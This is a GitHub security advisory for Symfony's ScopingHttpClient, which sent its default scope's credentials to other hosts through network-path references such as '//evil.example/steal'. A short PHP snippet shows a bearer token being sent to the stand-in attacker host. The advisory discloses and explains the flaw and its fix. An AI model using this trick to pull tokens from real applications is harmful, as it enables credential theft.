---
id: "ghsa-gq53-v8w2-gjhj"
title: "GHSA-gq53-v8w2-gjhj: Symfony: ScopingHttpClient Sends the Credentials of Its Default Scope to Other Origins Through Network-Path References"
aliases:
  - "GHSA-gq53-v8w2-gjhj"
  - "CVE-2026-121971"
order: 79738798
ghsa:
  id: "GHSA-gq53-v8w2-gjhj"
  severity: "HIGH"
  published: "2026-12-01T21:25:28Z"
  modified: "2026-12-01T21:25:28Z"
  ecosystems:
    - "Packagist"
  packages:
    - "symfony/http-client"
    - "symfony/symfony"
  cwes:
    - "CWE-200"
    - "CWE-522"
---

# GHSA-gq53-v8w2-gjhj: Symfony: ScopingHttpClient Sends the Credentials of Its Default Scope to Other Origins Through Network-Path References

| Field | Value |
| --- | --- |
| Advisory | GHSA-gq53-v8w2-gjhj |
| Aliases | CVE-2026-121971 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-200](https://cwe.mitre.org/data/definitions/200.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| Published | 2026-12-01T21:25:28Z |
| Modified | 2026-12-01T21:25:28Z |
| Reviewed by GitHub | 2026-12-01T21:25:28Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | symfony/http-client | introduced 0, fixed 5.4.56 |  |
| Packagist | symfony/http-client | introduced 6.0.0, fixed 6.4.50 |  |
| Packagist | symfony/http-client | introduced 7.0.0, fixed 7.4.23 |  |
| Packagist | symfony/http-client | introduced 8.0.0, fixed 8.1.11 |  |
| Packagist | symfony/symfony | introduced 0, fixed 5.4.56 |  |
| Packagist | symfony/symfony | introduced 6.0.0, fixed 6.4.50 |  |
| Packagist | symfony/symfony | introduced 7.0.0, fixed 7.4.23 |  |
| Packagist | symfony/symfony | introduced 8.0.0, fixed 8.1.11 |  |

## Details

##### Description

`ScopingHttpClient` applies the options of a scope, such as `auth_bearer`, `auth_basic`, `headers` or `local_cert`, to the URLs that match that scope only. A relative URL is resolved against the `base_uri` of the default scope, and the options of that scope were merged before the URL was resolved. A network-path reference such as `//evil.example/steal` carries its own host: it resolves to a URL outside of the base URI's origin, which no scope matches, yet it kept the merged options, so the request was sent to that host with the credentials of the default scope. The absolute spelling of the same URL, `https://evil.example/steal`, gets none of them.

```php
$client = ScopingHttpClient::forBaseUri(HttpClient::create(), 'https://api.example.com/', [
    'auth_bearer' => 'secret',
]);

$client->request('GET', '//evil.example/steal'); // sent to evil.example with "Authorization: Bearer secret"
```

This is how `HttpClient::createForBaseUri()` builds its client, and how the scoped clients configured with a `base_uri` under `framework.http_client.scoped_clients` are built. An application is exposed when an attacker controls the beginning of a URL passed to such a client, for example a path taken from user input or a URL taken from a remote API response. The same happened for another port or a user-info part on the same host, and when the resolved URL matched another scope, the credentials of the default scope were sent instead of that scope's own.

##### Resolution

After resolving a relative URL against the base URI of the default scope, `ScopingHttpClient` now compares the scheme and authority of the result with those of the base URI, parsed the way the request is sent. When they differ, the options of the default scope are dropped and the URL is matched against the scopes as if it had been passed in its absolute form. Relative URLs that stay on the scheme and authority of the base URI keep the options, including those that resolve outside of its path.

The user-info part counts as part of the authority: `//user@api.example.com/` does not receive the options of the default scope anymore.

The patches for this issue are available [here](https://github.com/symfony/symfony/commit/64c34e85bd03b3f8a735d8e1af393659dda91d7c) for branch 5.4 (and forward-ported to 6.4, 7.4, 8.1 and 8.2).

##### Credits

Symfony would like to thank [Thomas Chauchefoin](https://github.com/thomas-chauchefoin-tob) from Trail of Bits for reporting the issue and Nicolas Grekas for providing the fix.

Symfony would also like to thank [Bruno Dias](https://github.com/cx-bruno-dias) and [Catarina Amorim](https://github.com/cx-catarina-amorim) from Checkmarx for their help getting a CVE assigned.

## References

- WEB: <https://github.com/symfony/symfony/security/advisories/GHSA-gq53-v8w2-gjhj>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-121971>
- WEB: <https://github.com/symfony/symfony/commit/64c34e85bd03b3f8a735d8e1af393659dda91d7c>
- WEB: <https://github.com/FriendsOfPHP/security-advisories/blob/master/symfony/http-client/CVE-2026-121971.yaml>
- WEB: <https://github.com/FriendsOfPHP/security-advisories/blob/master/symfony/symfony/CVE-2026-121971.yaml>
- PACKAGE: <https://github.com/symfony/symfony>
- WEB: <https://github.com/symfony/symfony/releases/tag/v5.4.56>
- WEB: <https://github.com/symfony/symfony/releases/tag/v6.4.50>
- WEB: <https://github.com/symfony/symfony/releases/tag/v7.4.23>
- WEB: <https://github.com/symfony/symfony/releases/tag/v8.1.11>
